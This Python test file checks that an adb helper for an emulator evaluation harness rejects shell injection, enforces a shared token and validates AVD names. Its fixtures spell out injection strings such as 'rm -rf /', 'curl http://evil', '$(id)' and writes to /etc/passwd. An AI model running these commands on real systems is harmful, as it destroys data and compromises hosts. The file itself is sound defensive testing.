"""The eval helper must not be a shell on the host (issue #15).

``adb_client.py`` runs inside a ``--privileged`` container and accepts an adb
command string over HTTP. The first version checked ``startswith("adb")`` and
then ran the rest through ``shell=True``, so ``adb shell; <anything>`` executed
on the host if the published port was reachable. These tests pin the three
things that stop it: no shell, a validated AVD name, and a shared secret.
"""
import importlib
import os
import sys

import pytest

pytest.importorskip("flask")

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, ROOT)


@pytest.fixture()
def helper(monkeypatch):
    monkeypatch.setenv("ADB_HELPER_TOKEN", "s3cret")
    sys.modules.pop("adb_client", None)
    module = importlib.import_module("adb_client")
    yield module
    sys.modules.pop("adb_client", None)


INJECTIONS = [
    "adb shell; rm -rf /",
    "adb shell && curl http://evil",
    "adb shell $(id)",
    "adb shell `id`",
    "adb shell | tee /tmp/x",
    "adb shell > /etc/passwd",
    "adb shell\nid",
]


@pytest.mark.parametrize("command", INJECTIONS)
def test_shell_metacharacters_are_refused(helper, command):
    with pytest.raises(helper.UnsafeCommand):
        helper.split_adb_command(command)


def test_something_that_is_not_adb_is_refused(helper):
    with pytest.raises(helper.UnsafeCommand):
        helper.split_adb_command("rm -rf /")
    with pytest.raises(helper.UnsafeCommand):
        helper.split_adb_command("")


def test_a_normal_command_becomes_an_argv(helper):
    argv = helper.split_adb_command("adb -s emulator-5554 shell getprop init.svc.bootanim")
    assert argv[0] == helper.ADB_BIN
    assert argv[1:] == ["-s", "emulator-5554", "shell", "getprop", "init.svc.bootanim"]


def test_the_command_runs_without_a_shell(helper, monkeypatch):
    seen = {}

    class FakeResult:
        returncode = 0
        stdout = "ok"
        stderr = ""

    def fake_run(argv, **kwargs):
        seen["argv"] = argv
        seen["shell"] = kwargs.get("shell", False)
        return FakeResult()

    monkeypatch.setattr(helper.subprocess, "run", fake_run)
    assert helper.EmulatorController.execute_adb("adb devices") == "ok"
    assert seen["argv"] == [helper.ADB_BIN, "devices"]
    assert seen["shell"] is False


def test_an_avd_name_cannot_be_an_emulator_option(helper):
    assert helper.validate_avd_name("Pixel_7_Pro_API_33") == "Pixel_7_Pro_API_33"
    for bad in ("-rf", "../x", "a;b", "", "  "):
        with pytest.raises(helper.UnsafeCommand):
            helper.validate_avd_name(bad)


def test_routes_need_the_shared_secret(helper):
    client = helper.app.test_client()
    assert client.post("/execute", json={"command": "adb devices"}).status_code == 401
    assert client.post("/execute", json={"command": "adb devices"},
                       headers={"X-ADB-Token": "wrong"}).status_code == 401


def test_routes_reject_unsafe_input_when_authorised(helper):
    client = helper.app.test_client()
    headers = {"X-ADB-Token": "s3cret"}
    injected = client.post("/execute", json={"command": "adb shell; id"}, headers=headers)
    assert injected.status_code == 400
    bad_avd = client.post("/start", json={"avd_name": "-rf"}, headers=headers)
    assert bad_avd.status_code == 400


def _load_setting_adb_queries(rel_path):
    import re

    path = os.path.join(ROOT, rel_path)
    with open(path, encoding="utf-8") as fh:
        return [m.strip() for m in re.findall(r"^\s*adb_query:\s*(.+)$", fh.read(), flags=re.MULTILINE)]


def _load_docker_utils(rel_path, module_name):
    import importlib.util

    spec = importlib.util.spec_from_file_location(module_name, os.path.join(ROOT, rel_path))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


@pytest.mark.parametrize(
    "utils_path,yaml_path",
    [
        ("evaluation/docker_utils.py", "evaluation/config/setting.yaml"),
        ("phonecli_android/evaluation/docker_utils.py", "phonecli_android/evaluation/config/setting.yaml"),
    ],
)
def test_setting_adb_queries_work_through_docker_helper(helper, monkeypatch, utils_path, yaml_path):
    pytest.importorskip("requests")
    docker_utils = _load_docker_utils(utils_path, "test_docker_utils_mod")
    docker_utils._HELPER_TOKENS[6060] = "s3cret"

    client = helper.app.test_client()
    seen_argvs = []

    class FakeResult:
        def __init__(self, stdout):
            self.returncode = 0
            self.stdout = stdout
            self.stderr = ""

    def fake_run(argv, **kwargs):
        seen_argvs.append((argv, kwargs.get("shell", False)))
        cmd_tail = " ".join(argv[3:])
        if cmd_tail == "shell settings list system":
            return FakeResult("volume_music=3\nvolume_ring_speaker=0\nvolume_alarm_speaker=7\n")
        if cmd_tail == "shell pm list packages":
            return FakeResult("package:com.android.settings\npackage:com.booking\n")
        return FakeResult("ok\n")

    class FakeResponse:
        def __init__(self, resp):
            self._resp = resp

        def json(self):
            return self._resp.get_json()

    def fake_post(url, headers=None, data=None, timeout=None):
        import json as _json

        resp = client.post("/execute", json=_json.loads(data), headers=headers)
        return FakeResponse(resp)

    monkeypatch.setattr(helper.subprocess, "run", fake_run)
    monkeypatch.setattr(docker_utils.requests, "post", fake_post)

    queries = _load_setting_adb_queries(yaml_path)
    assert len(queries) == 8

    outputs = {}
    for query in queries:
        prefixed = query.replace("adb", "adb -s emulator-5554 ")
        res = docker_utils.execute_adb_command(6060, prefixed)
        assert "result" in res, f"query failed: {query!r} -> {res!r}"
        outputs[query] = res["result"]

    assert outputs["adb shell settings list system | grep volume_ring_speaker"] == "volume_ring_speaker=0"
    assert outputs["adb shell settings list system | grep volume_alarm_speaker"] == "volume_alarm_speaker=7"
    assert outputs["adb shell pm list packages | grep 'com.booking'"] == "package:com.booking"
    assert all(shell is False for _, shell in seen_argvs)

    rejected = docker_utils.execute_adb_command(6060, "adb -s emulator-5554 shell | tee /tmp/x")
    assert "error" in rejected and "result" not in rejected

    for bad_piped in (
        "adb -s emulator-5554 shell ls; rm -rf / | grep foo",
        "adb -s emulator-5554 shell ls | grep foo; id",
        "adb -s emulator-5554 shell ls | grep foo | tee /tmp/x",
        "adb -s emulator-5554 shell ls | grep 'unclosed",
        "adb -s emulator-5554 shell ls | grep '^foo'",
        "adb -s emulator-5554 shell ls | grep 'a.*b'",
        "adb -s emulator-5554 shell ls | grep '$(id)'",
    ):
        res = docker_utils.execute_adb_command(6060, bad_piped)
        assert "error" in res and "result" not in res

    no_match = docker_utils.execute_adb_command(
        6060, "adb -s emulator-5554 shell pm list packages | grep 'com.absent'"
    )
    assert no_match == {"result": ""}
